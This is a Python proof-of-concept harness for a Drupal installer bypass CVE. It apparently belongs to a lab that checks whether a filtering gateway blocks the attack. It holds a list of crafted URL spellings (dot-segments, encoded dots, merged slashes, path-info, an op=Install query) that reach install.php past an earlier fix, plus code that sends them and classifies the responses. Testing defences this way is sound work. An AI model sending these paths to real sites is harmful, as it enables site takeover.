#!/usr/bin/env python3
"""PoC harness for CVE-2026-136716 (SA-CORE-2026-019, GHSA-qqvx-wc6h-6prm).

What this CVE's exploit *is*, per the advisory and the follow-up reporting:

    The same installer the week-old SA-CORE-2026-017 fix (CVE-2026-132165)
    sits on, reached by request paths the 017 fix did not close. The advisory:
    "certain sites in unusual or incomplete install states remain vulnerable to
    site takeover following that advisory"; "Updating to Drupal 10.6.22,
    11.3.22 or 11.4.13 did not protect your site from SA-CORE-2026-019"; "This
    is being exploited in the wild." The GHSA names the mechanism - "Forceful
    Browsing" (CWE-754). The vendor's own check set for the 017 mitigation is
    three requests (curl -I /core/install.php, curl -IL /install.php,
    curl -I /core/install.php/foo), and the check guide hunts logs for
    "requests containing op= or id=" - so the attack surface is enumerated by
    URL spellings of the two installer locations, which is exactly what the
    gateway's prefix projection can claim.

    The CVE-2026-132165 store entry claims the two canonical URIs. Its own
    comment enumerated the spellings its anchored regexes left unclaimed
    (measured on drupal:11.4.12 and quoted there: /core/../core/install.php,
    /a/b/../../core/install.php, //core/install.php, /core/install%2Ephp -
    each served by Apache resolving the path onto install.php) and left them
    as a documented gap. For this CVE those spellings ARE the surface: the
    attacker forces browsing past the fixed URI. This harness sends the full
    set - the two canonical paths plus every measured spelling of both
    locations - and classifies every answer with the shared taxonomy.

Modes (the same shape as lab/drupal-132165/poc.py, ported from
lab/php-129496/poc.py so every app-layer PoC reports in one vocabulary):

    check    - the victim's own answers for the whole path set; refuses a
               target that is not an installed Drupal (reads X-Generator /
               Server so the victim's version is the target's own words) and
               prints each path's status/size/body-hash - the matrix form the
               lab/apps/drupal.md runbook demands before any size is quoted.
    exploit  - send each request path, classify the answer:
               `app-answer`      -> the app served it (the vulnerable behaviour:
                                   for this CVE, the installer still answering
                                   in a spelling the 017 fix did not close)
               `gateway-inline`  -> the fleet-filter gateway answered its
                                   deception profile; the app never saw it
                                   (CONTROLLED)
               `gateway-upstream-error (502)` -> the app died mid-request
               anything else     -> reported, never a silent pass.
             Exit 0 only if EVERY path was served by the app (EXPLOITED);
             1 if any path was gateway-inline (CONTROLLED); 2 on an answer
             the taxonomy cannot name.

No --restart-cmd and no race harness: like 132165's, this CVE's published
reproduction is curl-shaped requests, and the single-request surface (which
spelling gets which answer) is fully deterministic; the reinstall-race
frequency belongs to the 017 write-up's measurement, not to this entry.
"""

import argparse
import hashlib
import http.client
import re
import sys

# The full forceful-browsing set for the two installer locations. Canonical
# spellings are the 132165 entry's claims (they answer in every arm of this
# CVE's A/B and prove the arms' gateway is alive); every other line is a
# spelling this entry's variants claim. The comment columns name the
# mechanism: [canon], [dot-segment], [merged-slash], [encoded-dot],
# [path-info], [op=] (the installer form-submit query the check guide hunts).
EXPLOIT_PATHS = (
    "/core/install.php",                                  # [canon] 132165:installer_core
    "/core/install.php?langcode=en&profile=standard",     # [canon] the 017 write-up's request
    "/core/install.php/foo",                              # [path-info]
    "/core/install%2ephp",                                # [encoded-dot] lowercase hex (filename dot as %2e)
    "/core/install%2Ephp",                                # [encoded-dot] uppercase hex
    "/core/../core/install.php",                          # [dot-segment]
    "/core/../core/install.php?langcode=en&profile=standard",
    "/core/../core/install.php?op=Install",               # [op=]
    "//core/install.php",                                 # [merged-slash]
    "/a/b/../../core/install.php",                        # [dot-segment] walk from anywhere
    "/./core/install.php",                                # [dot-segment] single-dot
    "/install.php",                                       # [canon] 132165:install_php_root (301 on D8+)
    "//install.php",                                      # [merged-slash] root
    "/install%2ephp",                                     # [encoded-dot] root
    "/install%2Ephp",                                     # [encoded-dot] root, uppercase
    "/install.php/foo",                                   # [path-info] root
    "//install.php/foo",                                  # [path-info] on the merged form
    "/update.php",                                        # control: a different exposed script
    "/",                                                  # control: the site front page
)

VULN_TITLE = "Drupal already installed | Drupal"  # installed-site installer page (017's own answer, unchanged in 019)


def fetch_raw(base, path, timeout=30):
    """GET one path exactly as written, with NO redirect following (curl semantics).

    http.client sends the path it is given (no dot-segment normalisation, no
    percent re-encoding) and, unlike urllib.request, never follows a 3xx - which
    matters here: a victim's own 301 from //install.php to /core/install.php,
    followed automatically, lands the request on a different rule's prefix and
    misattributes the answer (measured 2026-11-29: the PoC's urllib run reported
    `//install.php -> gateway-inline` while the actual response was the app's
    own 301; the inline 404 came from the followed hop, and the spool recorded
    it against prefix:/core/install.php - which belongs to the 132165 entry, not
    to any request the bypass set made). Returns (status, headers, body_bytes).
    """
    scheme, _, netloc = base.partition("//")
    netloc = netloc.rstrip("/")
    conn = http.client.HTTPConnection(netloc, timeout=timeout)
    conn.request("GET", path, headers={"User-Agent": "curl/8.18.0", "Accept": "*/*"})
    resp = conn.getresponse()
    body = resp.read(65536)
    headers = {k: v for k, v in resp.getheaders()}
    conn.close()
    return resp.status, headers, body


def title_of(body):
    match = re.search(r"<title>([^<]*)</title>", body, re.I)
    return match.group(1).strip() if match else None


def classify(status, headers, body):
    """The shared answer taxonomy (lab/drupal-132165/poc.py, from lab/php-129496/poc.py)."""
    deception = headers.get("X-Fleet-Filter-Deception") or headers.get("x-fleet-filter-deception")
    if deception:
        return "gateway-inline", "gateway-inline (%s %s)" % (status, deception)
    if status == 502:
        return "gateway-upstream-error", "gateway-upstream-error (%s)" % status
    if status in (200, 301, 302):
        detail = "%d" % status
        title = title_of(body)
        generator = headers.get("X-Generator") or headers.get("x-generator") or ""
        server = headers.get("Server") or headers.get("server") or ""
        if title:
            detail += ", title %r" % title
        if generator:
            detail += ", X-Generator %r" % generator
        detail += ", Server %r" % server
        return "app-answer", detail
    return "other", str(status)


def check(args):
    """Full path matrix against the target: status, size, body sha256 (the runbook's matrix form)."""
    ok = True
    for path in EXPLOIT_PATHS:
        status, headers, body_bytes = fetch_raw(args.target, path)
        body = body_bytes.decode("utf-8", "replace")
        kind, detail = classify(status, headers, body)
        print("check: %-48s -> %s | %d bytes sha256 %s"
              % (path, detail if kind == "app-answer" else "%s %s" % (kind, detail),
                 len(body_bytes), hashlib.sha256(body_bytes).hexdigest()))
        if path == "/" and args.expect_site and args.expect_site not in (title_of(body) or ""):
            print("check: REFUSED - front page title %r does not name %r"
                  % (title_of(body), args.expect_site))
            ok = False
        if path == "/core/install.php" and args.expect_title and title_of(body) != args.expect_title:
            print("check: REFUSED - installer title is %r, expected %r"
                  % (title_of(body), args.expect_title))
            ok = False
    _, gen_headers, _ = fetch_raw(args.target, "/")
    for header in ("X-Generator", "Server", "X-Powered-By"):
        value = gen_headers.get(header) or gen_headers.get(header.lower())
        if value:
            print("check: victim's own %s: %s" % (header, value))
    print("check: %s" % ("OK" if ok else "REFUSED"))
    return 0 if ok else 2


def exploit(args):
    """Send the forceful-browsing set and verdict it path by path."""
    paths = args.path or list(EXPLOIT_PATHS)
    kinds = {}
    for path in paths:
        status, headers, body_bytes = fetch_raw(args.target, path)
        body = body_bytes.decode("utf-8", "replace")
        kind, detail = classify(status, headers, body)
        if args.expect_title and path == "/core/install.php" and kind == "app-answer" \
                and title_of(body) != args.expect_title:
            kind = "other"
            detail += " (title not the expected installer page)"
        kinds[path] = kind
        print("exploit: GET %-48s -> %s (%s)" % (path, kind, detail))
    served = sum(1 for k in kinds.values() if k == "app-answer")
    inline = sum(1 for k in kinds.values() if k == "gateway-inline")
    other = len(kinds) - served - inline
    print("exploit: target=%s paths=%d app-answer=%d gateway-inline=%d other=%d"
          % (args.target, len(kinds), served, inline, other))
    if other:
        print("exploit: NOT CLASSIFIED (%d paths answered something the taxonomy cannot name)"
              % other)
        return 2
    if served == len(kinds):
        print("exploit: EXPLOITED (every path was served by the app: with this entry excluded the"
              " forceful-browsing requests still reach the installer - the state this CVE is about)")
        return 0
    if inline == len(kinds):
        print("exploit: CONTROLLED (every path answered by the gateway, the app never saw one)"
              " - the with-control answer for the full set")
        return 1
    print("exploit: MIXED - some paths claimed, some served; the split names which entry claimed"
          " which spelling (compare claim keys against the store's variants)")
    return 1


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("mode", choices=("check", "exploit"))
    ap.add_argument("--target", required=True, help="http://host:port of the victim or of a gateway")
    ap.add_argument("--path", action="append", default=[],
                    help="exploit: send only this path (repeatable); default: the full set")
    ap.add_argument("--expect-site", default="", help="check: site name the front page title must contain")
    ap.add_argument("--expect-title", default="", help="check/exploit: exact installer <title> required"
                        " on /core/install.php for an app-answer to count (the 017 installed-site"
                        " page; empty = accept any app title)")
    args = ap.parse_args()
    return check(args) if args.mode == "check" else exploit(args)


if __name__ == "__main__":
    sys.exit(main())
